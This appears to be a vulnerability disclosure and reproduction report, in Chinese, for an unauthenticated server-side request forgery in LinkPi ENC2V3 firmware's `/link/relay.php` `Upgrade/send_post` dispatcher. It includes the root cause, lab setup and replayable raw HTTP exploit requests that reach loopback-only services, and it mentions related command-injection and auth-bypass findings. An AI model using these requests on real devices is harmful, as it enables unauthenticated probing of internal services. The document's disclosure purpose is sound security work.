# VULN-relay-upgrade-ssrf —— LinkPi 20260930 多机型（1/28 机型 PASS，一 ID 一根因）：`/link/relay.php` 未认证 SSRF（`Upgrade::send_post` 任意 URL 服务端请求）

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（1/28，均 PASS）**：enc2v3
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-relay-upgrade-ssrf.py`、`evidence/VULN-relay-upgrade-ssrf.pcap` 取自该机型
- **证据**：`evidence/VULN-relay-upgrade-ssrf.pcap`（66 帧，sha256 `7d7671bc554c66ef3bb808cc7468cb3e0c03919a263d584fb0115f22b318e7fb`，nonce `RV-7ab2a2a49571b1559aedd69b`）；`poc/VULN-relay-upgrade-ssrf.py`
- **估计严重度**：5.3（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N）
- **未列入机型（27/28）**：ahd01, c3531dv200, dec2, dp01, enc1, enc1pro, enc1v2, enc1v3, enc2, enc2v2_hi3531dv200, enc2v2_ss528, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5, enc5v2, enc8, enc9, encs1, encs1pro, encsh, encshv2, mini, rec1, uvc2, vga1（未取得 PASS 校验，不计入本 ID 的受影响机型声明）

## 受影响机型与逐机型证据（1/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 66 | send_post GET http://127.0.0.1:18080/cgi-bin/probe?n=RV-7ab2a2a49571b1559a -> echoed 'probe:n=RV-7ab2a2a49571b1559aedd69b&k=9940eb9b'; loopback-only 127.0.0.1:8888/stat reached (200 XML -> 返回格式异常) |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/ctx/upgrade.php` `Upgrade::send_post()`（经 `/link/webflex/link/relay.php` 未认证派发）
- 根因：
  - `relay.php` 未鉴权即派发 `Link\Ctx\<class>` 的公有方法（`ReflectionClass` + `invokeArgs($obj, [$param['data']])`）。
  - `Upgrade::send_post($url, $data = null)` 的 `$url` 直接取自请求的 `data` 字段（`data` 为 null 时走无 context 的 `file_get_contents($url)`，即服务端 GET），未做 scheme/host 白名单或内网地址过滤（upgrade.php:64-91）。
  - `send_post` 把响应 JSON 的 `data` 成员交给 `handleRet(...)` 原样回显；200 非 JSON 回 `返回格式异常`（data `500`），连接被拒回 `请求异常`（data null），404 回 `函数未找到`（data `404`）。
- 触发：未认证 `POST /link/relay.php`，JSON `{"url":"Upgrade/send_post","data":"http://127.0.0.1:18080/cgi-bin/probe?n=<nonce>&k=<hex>"}`。
- 可观察现象（实测）：
  - 响应 `data` 为 `probe:n=<nonce>&k=<hex>`：php-fpm 在容器内对仅监听 127.0.0.1:18080 的探针 CGI 发起了 GET，并把其 JSON `data` 回显（该端口未 publish，PoC 从容器外直连得 HTTP 0）。
  - 对照 `data=http://127.0.0.1:1/x`（无服务）→ `请求异常`；`data=http://127.0.0.1:8888/stat`（未发布的 loopback RTMP stat，200 XML）→ `返回格式异常`。
  - 同一次运行里 `/dashboard.php` 始终 302（Web 层未受影响）。
- 证据：`evidence/VULN-relay-upgrade-ssrf.pcap`（66 帧，sha256 `7d7671bc554c66ef3bb808cc7468cb3e0c03919a263d584fb0115f22b318e7fb`）、`poc/VULN-relay-upgrade-ssrf.py`、本报告
- 估计严重度：5.3（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N）

## 2. 前置条件与边界

- 需要的运行状态：仅 nginx + php-fpm（镜像已起）。无 daemon/watcher/重启；`file_get_contents` 在该 relay 请求内同步执行。
- 容器里 docker 只发布 80/tcp；`127.0.0.1:8888`（vendor nginx RTMP stat，nginx.conf 的 server 块）与 `127.0.0.1:18080`（本轮探针）都不在发布端口上，只能由服务端发起访问。
- 本轮复现的探针监听（busybox httpd + CGI，只回显 QUERY_STRING）是 setup 阶段用 docker exec 起的一次性服务端目标（见 §4），不在镜像内；它给 SSRF 一个只有服务端可达、可读回 nonce 的响应。
- 与已交付条目的关系：与 CVE-2026-155911（`Root::delResFile`）及 `VULN-relay-ctx-cmdinj-multi` 等共用 relay.php 的未认证派发器，但本条是 SSRF（任意 URL 服务端请求/内部端口探测），没有 exec sink；同源的 `Upgrade::getSystemAliase` 等固定请求 `help.linkpi.cn`，不是任意 URL。
- 跨机型：`link/webflex` 与 ENC2V2 SS528V100 逐字节一致，`relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`、`upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 在容器内起一个只监听 127.0.0.1:18080 的一次性 busybox httpd CGI 探针（把 QUERY_STRING 作为 `{"data":"probe:<qs>"}` 回显），作为 SSRF 的服务端可达对照目标（未 publish，容器外直连失败）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc2v3_20260930 sh -c 'mkdir -p /tmp/ssrf-www/cgi-bin && echo IyEvYmluL3NoCnByaW50ZiAnQ29udGVudC1UeXBlOiBhcHBsaWNhdGlvbi9qc29uXHJcblxyXG4nCnByaW50ZiAneyJkYXRhIjoicHJvYmU6JXMifScgIiRRVUVSWV9TVFJJTkciCg== | /hostbin/busybox base64 -d > /tmp/ssrf-www/cgi-bin/probe && chmod 755 /tmp/ssrf-www/cgi-bin/probe'
docker exec -d linkpi_enc2v3_20260930 /hostbin/busybox httpd -f -p 127.0.0.1:18080 -h /tmp/ssrf-www
# 等探针就绪（容器内 wget http://127.0.0.1:18080/cgi-bin/probe?ready=1 -> probe:ready=1）后再运行 PoC
# 探针 CGI（base64 原文）：#!/bin/sh + printf 'Content-Type: application/json\r\n\r\n' + printf '{"data":"probe:%s"}' "$QUERY_STRING"
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-upgrade-ssrf.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-upgrade-ssrf \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/relay.php` | 200 |  |
| 32 | `POST /link/relay.php` | 200 |  |
| 46 | `POST /link/relay.php` | 200 |  |
| 59 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7ab2a2a49571b1559aedd69b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=70e7b49a3569b4d5d10958bd0b501446; path=/
Location: /login.php
```

### 第 2 步：对照：`POST /link/relay.php` → `Upgrade/send_post` 指向关闭的 loopback 端口 `127.0.0.1:1/x` → `请求异常`（无服务）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 60
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7ab2a2a49571b1559aedd69b
Connection: close

{"url": "Upgrade/send_post", "data": "http://127.0.0.1:1/x"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=8a42af9ee24a407c5eb4be6b36b93c93; path=/

{
    "data": null,
    "status": "error",
    "msg": "请求异常"
}
```

### 第 3 步：触发：未认证 `POST /link/relay.php` → `Upgrade/send_post`，`data=http://127.0.0.1:18080/cgi-bin/probe?n=<nonce>&k=<hex>`（容器内 loopback 探针，未 publish）→ 响应 `data` 回显 `probe:n=<nonce>&k=<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 117
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7ab2a2a49571b1559aedd69b
Connection: close

{"url": "Upgrade/send_post", "data": "http://127.0.0.1:18080/cgi-bin/probe?n=RV-7ab2a2a49571b1559aedd69b&k=9940eb9b"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=43716f6acb248b2818aab65cfe02b824; path=/

{
    "data": "probe:n=RV-7ab2a2a49571b1559aedd69b&k=9940eb9b",
    "status": "success",
    "msg": "执行成功"
}
```

### 第 4 步：验证：`POST /link/relay.php` → `Upgrade/send_post`，`data=http://127.0.0.1:8888/stat`（未发布的 vendor nginx RTMP stat，200 XML）→ `返回格式异常`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 66
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-7ab2a2a49571b1559aedd69b
Connection: close

{"url": "Upgrade/send_post", "data": "http://127.0.0.1:8888/stat"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=1f079ae838dd5ad6a4d76416130c28a3; path=/

{
    "data": "500",
    "status": "error",
    "msg": "返回格式异常"
}
```

### 第 5 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-7ab2a2a49571b1559aedd69b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=39ac76bceac483cdbd24513da294637f; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-upgrade-ssrf.pcap`：**66 帧**；sha256 `7d7671bc554c66ef3bb808cc7468cb3e0c03919a263d584fb0115f22b318e7fb`
- nonce：`RV-7ab2a2a49571b1559aedd69b`（MANIFEST 同名；PCAP 原始字节出现 **7** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57968`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: direct GET to the loopback-only probe listener (host:18080) from the untrusted client fails: HTTP 0` |
| PASS | `control: relay Upgrade/send_post to closed loopback port 127.0.0.1:1 -> error 请求异常 (no service): HTTP 200 body[:120]='{     "data": null,     "status": "error",     "msg": "请求异常" }'` |
| PASS | `trigger: POST /link/relay.php Upgrade/send_post url=127.0.0.1:18080 -> response data echoes 'probe:n=RV-7ab2a2a49571b1559aedd69b&k=9940eb9b': HTTP 200 body[:200]='{     "data": "probe:n=RV-7ab2a2a49571b1559aedd69b&k=9940eb9b",     "status": "success",     "msg": "执行成功" }'` |
| PASS | `verify: SSRF reached loopback-only vendor nginx RTMP stat 127.0.0.1:8888/stat (200 XML -> 返回格式异常): HTTP 200 body[:120]='{     "data": "500",     "status": "error",     "msg": "返回格式异常" }'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；本条判定不依赖来源地址（SSRF 的证据是服务端对仅 loopback 可达目标的请求与 nonce 回显，而不是来源 IP）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（容器外直连 loopback 探针失败 / 关闭端口回 `请求异常`）+ 触发（`Upgrade/send_post` 命中 loopback 探针并在响应 `data` 中回显 nonce）+ 内部服务对照（`127.0.0.1:8888/stat` 回 `返回格式异常`）。HTTP 200 不单独作为成功依据，须有响应 `data` 中可核对的回显。

## 7. 没测 / 未成功的部分（如实边界）

- 对真实外网/metadata 地址的访问（容器隔离、无外网出口），只测了容器 loopback 内部服务。
- 对 8081 / 7857 / 7859 等需额外 daemon 才起的内部端口未实测。
- SSRF 对非 HTTP 协议（纯 TCP/UDP）的探测未测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 源码：`extracted/rootfs/link/webflex/link/relay.php`、`extracted/rootfs/link/webflex/link/ctx/upgrade.php`；`usr/nginx/conf/web.conf`（`location /RPC*` 代理）、`usr/nginx/conf/nginx.conf`（listen 8888）。
- 同源交付对照：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/`（同芯片同固件族）。
